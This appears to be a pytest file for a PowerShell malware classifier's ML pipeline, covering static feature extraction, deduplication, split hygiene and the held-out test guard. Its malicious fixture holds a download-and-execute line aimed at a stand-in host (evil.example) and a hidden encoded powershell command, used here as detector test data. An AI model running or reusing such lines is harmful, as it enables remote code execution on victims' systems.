"""Focused tests for the script ML foundation pipeline (script sprint sections 15, 16, 23).

Synthetic fixtures only: no archive is opened, no model is fitted and no full
dataset is read, so these run fast enough to be worth running.

What is pinned, and why each claim could otherwise be silently false:

* **Extraction is deterministic and matches the schema contract.** A feature
  vector whose key order drifts from the schema still has the right *length*,
  so a length check would pass while the model scored column 12 as column 13.
* **The extractor cannot execute anything.** The sprint's central security
  promise is that every script is read as bytes. That is checked by parsing the
  module's AST, not by reading its docstring.
* **Detection follows content, not the name.** The brief requires detected type
  to be distinguished from file extension; without a test, "trust the extension"
  would be indistinguishable from "detect the type".
* **Deduplication excludes label conflicts rather than resolving them.** Keeping
  one of two contradictory labels is a silent relabel, and keeping both puts the
  same bytes on both sides of the split.
* **The split is disjoint and reproducible.** A leaky or non-deterministic split
  would produce a held-out number that cannot be reproduced or that was
  influenced by training rows.
* **The test set refuses selection purposes.** The guard is the only thing
  standing between "we evaluated once" and "we picked the best test number".
"""

from __future__ import annotations

import numpy as np
import pytest

from malguard.ml.script_features import (
    detect_script_type,
    extract_script_features,
    feature_vector,
    sample_identity,
)
from malguard.ml.script_schema import FEATURE_COUNT, FEATURE_NAMES, SCHEMA_ID
from malguard.ml.training.selection import (
    SplitBundle,
    assert_test_untouched,
)
from scripts.ml.train_script_candidate import (
    CANDIDATES,
    SELECTION_METRIC,
    assert_static_extractor,
    build_bundle,
    build_sidecar,
    deduplicate,
    make_script_split,
    self_check,
)

BENIGN = (
    b"#Requires -Version 5.1\r\n"
    b"param([string]$Name)\r\n"
    b"function Get-Greeting($user) {\r\n"
    b'    Write-Host "Hello $user"\r\n'
    b"}\r\n"
    b"Get-Greeting -Name 'world'\r\n"
)
MALICIOUS = (
    b"IEX (New-Object Net.WebClient).DownloadString('http://evil.example/a')\r\n"
    b"powershell.exe -ExecutionPolicy Bypass -nop -w hidden -EncodedCommand AAAA\r\n"
    b"Start-Process calc.exe -WindowStyle Hidden\r\n"
)
SHELL = b"#!/bin/bash\nif [ -f /etc/passwd ]; then\n  echo hi\nfi\nexit 0\n"

FIXTURES = {
    "benign.ps1": BENIGN,
    "malicious.ps1": MALICIOUS,
    "shell_content.ps1": SHELL,
    "empty.ps1": b"",
    "binary.ps1": b"\x00\x01\x02\xff\xfe",
}


SEED_FIXTURE = 11


def _row(digest: str, label: int, *, filename: str = "a.ps1", size: int = 10) -> dict:
    return {
        "sha256": digest,
        "label": label,
        "filename": filename,
        "bytes": size,
        "detected_type": "powershell",
        "detection_score": 0.5,
    }


# --------------------------------------------------------------------------
# Section 15 -- feature extraction test
# --------------------------------------------------------------------------


def test_extraction_is_deterministic_and_matches_the_schema_contract() -> None:
    """Same bytes -> same vector, in exactly the contract's key order."""
    for name, raw in FIXTURES.items():
        first = extract_script_features(raw, name)
        second = extract_script_features(raw, name)
        assert first == second, f"non-deterministic extraction for {name}"
        assert list(first) == list(FEATURE_NAMES)
        assert len(feature_vector(raw, name)) == FEATURE_COUNT
        assert all(value == value for value in first.values()), "NaN in features"
        assert all(abs(value) != float("inf") for value in first.values())


def test_the_pre_training_gate_passes_on_synthetic_fixtures() -> None:
    """Section 15: the gate that must pass before the corpus is processed."""
    result = self_check()
    assert result["passed"] is True
    assert result["deterministic"] is True
    assert result["all_finite"] is True
    assert result["feature_count"] == FEATURE_COUNT
    # The pipeline's own fixture set is a superset of the ones named here, so a
    # gate that silently stopped checking some of them would still be caught.
    assert len(result["fixtures"]) >= len(FIXTURES)
    assert result["no_execution"]["static_only"] is True
    assert result["no_execution"]["forbidden_imports_found"] == []
    assert result["no_execution"]["forbidden_calls_found"] == []


def test_extraction_is_static_only_no_execution_no_subprocess() -> None:
    """Section 3: scripts are untrusted data, never executed."""
    proof = assert_static_extractor()
    assert proof["static_only"] is True
    assert proof["forbidden_imports_found"] == []
    assert proof["forbidden_calls_found"] == []
    # The claim must be re-checkable, so the proof names what was inspected.
    assert "subprocess" in proof["forbidden_modules"]
    assert "eval" in proof["forbidden_calls"]


def test_detection_reads_content_and_not_the_file_extension() -> None:
    """Section 12: detected type must be distinguished from the extension."""
    from_shell = detect_script_type(SHELL, "looks_like_powershell.ps1")
    assert from_shell[0] == "shell", "extension must not override content"

    from_empty = detect_script_type(b"", "innocent.ps1")
    assert from_empty[0] == "unknown"
    assert from_empty[1] == 0.0

    from_ps = detect_script_type(MALICIOUS, "payload.dat")
    assert from_ps[0] == "powershell"
    assert from_ps[1] > 0.0

    # The extension may break a tie, but only among types the bytes support.
    assert detect_script_type(SHELL, "x.ps1")[1] == detect_script_type(SHELL, "x.dat")[1]


def test_sample_identity_is_the_raw_byte_sha256() -> None:
    """Deduplication identity: byte-identical files are the same sample."""
    assert sample_identity(b"abc") == sample_identity(b"abc")
    assert sample_identity(b"abc") != sample_identity(b"abd")
    assert len(sample_identity(b"abc")) == 64


# --------------------------------------------------------------------------
# Section 10 -- deduplication
# --------------------------------------------------------------------------


def test_deduplication_removes_duplicates_and_excludes_label_conflicts() -> None:
    """Section 10/11: conflicts are excluded and counted, never relabelled."""
    rows = [
        _row("h1", 1),  # 0
        _row("h1", 1),  # 1 exact duplicate of 0 -> one row removed
        _row("h2", 1),  # 2
        _row("h2", 0),  # 3 same bytes, opposite label -> both excluded
        _row("h3", 0),  # 4
        _row("h4", 1, size=0),  # 5 empty -> excluded as invalid
        _row("h5", 7),  # 6 label outside {0,1} -> excluded as missing
        _row("h6", 1),  # 7
    ]
    kept, accounting = deduplicate(rows)

    assert accounting["rows_before_deduplication"] == 8
    assert accounting["distinct_sha256"] == 6
    assert accounting["label_conflict_rows_excluded"] == 2
    assert accounting["label_conflict_hashes"] == 1
    assert accounting["empty_rows_excluded"] == 1
    assert accounting["missing_label_rows_excluded"] == 1
    assert accounting["duplicates_removed"] == 1
    assert accounting["rows_after_deduplication"] == int(kept.size) == 3
    assert accounting["source_dataset_modified"] is False
    assert accounting["identity"] == "SHA-256 of raw file bytes"

    # h2 goes entirely (conflict), h5 is empty, h6 has no legal label.
    surviving = {rows[int(i)]["sha256"] for i in kept}
    assert surviving == {"h1", "h3", "h6"}


def test_the_split_never_leaks_and_is_reproducible_from_the_seed() -> None:
    """Section 16: disjoint partitions, deterministic given the seed."""
    y = np.asarray([0] * 60 + [1] * 60, dtype=np.int64)
    accounting = {"rows_before_deduplication": 120, "rows_after_deduplication": 120}

    first = build_bundle(y, seed=7, accounting=accounting)
    second = build_bundle(y, seed=7, accounting=accounting)
    other = build_bundle(y, seed=8, accounting=accounting)

    assert np.array_equal(first.train, second.train)
    assert np.array_equal(first.validation, second.validation)
    assert np.array_equal(first.test, second.test)
    assert first.fingerprint() == second.fingerprint()
    assert not np.array_equal(first.test, other.test)

    partitions = [first.train, first.validation, first.test]
    combined = np.concatenate(partitions)
    assert combined.size == 120
    assert np.unique(combined).size == 120, "a row appears in two partitions"
    first.assert_disjoint()

    for rows in partitions:
        labels = y[rows]
        assert abs(labels.mean() - 0.5) < 0.06, "split is not stratified by label"

    assert first.sizes()["challenge"] == 0
    assert first.extra["strategy"] == "stratified_random_after_deduplication"
    assert first.extra["temporal_available"] is False

    # The three fractions must describe the whole corpus, not a rounded subset.
    train, validation, test, report = make_script_split(
        y, seed=SEED_FIXTURE, fractions={"train": 0.7, "validation": 0.15, "test": 0.15}
    )
    assert train.size + validation.size + test.size == y.size == 120
    assert report["temporal_reason"]


# --------------------------------------------------------------------------
# Section 16/18 -- the held-out test guard
# --------------------------------------------------------------------------


def test_test_rows_are_refused_for_every_selection_purpose() -> None:
    """Sections 16/18: the test set may never feed a selection decision."""
    from malguard.ml.training.selection import TestPurpose, TestSetContaminationError

    bundle = SplitBundle(
        train=np.arange(0, 6, dtype=np.int64),
        validation=np.arange(6, 8, dtype=np.int64),
        test=np.arange(8, 10, dtype=np.int64),
        challenge=np.zeros(0, dtype=np.int64),
        description="fixture",
    )
    for purpose in ("model_selection", "threshold_selection", "early_stopping"):
        with pytest.raises(TestSetContaminationError):
            bundle.test_rows(purpose=TestPurpose.FINAL_EVALUATION, decision=purpose)

    with pytest.raises(TestSetContaminationError):
        bundle.rows("test")

    rows = bundle.test_rows(
        purpose=TestPurpose.FINAL_EVALUATION,
        decision="final_evaluation",
        detail="the one permitted read",
    )
    assert rows.size == 2
    assert_test_untouched(bundle.ledger, allow=1)

    bundle.test_rows(
        purpose=TestPurpose.FINAL_EVALUATION,
        decision="final_evaluation",
        detail="a second read",
    )
    with pytest.raises(TestSetContaminationError):
        assert_test_untouched(bundle.ledger, allow=1)


# --------------------------------------------------------------------------
# Sections 17/20 -- candidate grid and artifact
# --------------------------------------------------------------------------


def test_the_candidate_grid_is_three_fixed_configs_including_the_baseline() -> None:
    """Section 17: at most three configurations, and no search."""
    assert len(CANDIDATES) == 3
    roles = [str(c["role"]) for c in CANDIDATES]
    assert roles.count("baseline") == 1
    assert roles[0] == "baseline"
    assert all(c["early_stopping_rounds"] in (None, 200) for c in CANDIDATES)
    assert {str(c["model_type"]) for c in CANDIDATES} <= {
        "xgboost",
        "lightgbm",
        "random_forest",
    }
    assert len({str(c["name"]) for c in CANDIDATES}) == 3
    assert SELECTION_METRIC.startswith("validation MCC")


def test_the_sidecar_records_an_inactive_candidate_with_every_required_field() -> None:
    """Section 20: version, types, schema, digest, split, seed, threshold, metrics."""
    payload = {
        "feature_names": list(FEATURE_NAMES),
        "schema_id": SCHEMA_ID,
        "schema_version": "0.1.0",
        "threshold": 0.42,
        "threshold_objective": "youden_j",
        "model_type": "xgboost",
        "params": {"n_estimators": 400},
        "seed": 20261006,
        "dataset_digest": "abc123",
        "validation_metrics": {"mcc": 0.9},
        "test_metrics": {"mcc": 0.8},
        "trained_at": "2026-10-06T00:00:00+00:00",
        "provenance": {
            "dataset_identity": "wwe123/Benign_and_malicious_PowerShell_scripts",
            "split_strategy": "stratified_random_after_deduplication",
            "split_fingerprint": "fingerprint",
        },
    }
    sidecar = build_sidecar(payload)

    for key in (
        "version",
        "supported_script_types",
        "schema_id",
        "feature_count",
        "dataset_identity",
        "dataset_digest",
        "split_fingerprint",
        "model_type",
        "model_params",
        "random_seed",
        "threshold",
        "threshold_objective",
        "validation_metrics",
        "test_metrics",
        "trained_at",
        "capability",
        "activation",
    ):
        assert key in sidecar, f"sidecar is missing {key}"

    assert sidecar["version"] == "0.1.0"
    assert sidecar["status"] == "experimental_candidate"
    assert sidecar["is_active"] is False
    assert sidecar["activation"]["is_active"] is False
    assert sidecar["activation"]["auto_activate"] is False
    assert sidecar["feature_count"] == FEATURE_COUNT
    assert sidecar["supported_script_types"] == ["powershell"]
    assert sidecar["threshold_selected_on"] == "validation"
    # No caller can ask build_sidecar for an active candidate: the field is not
    # a parameter, so it cannot be flipped by an argument.
    assert "is_active" not in payload
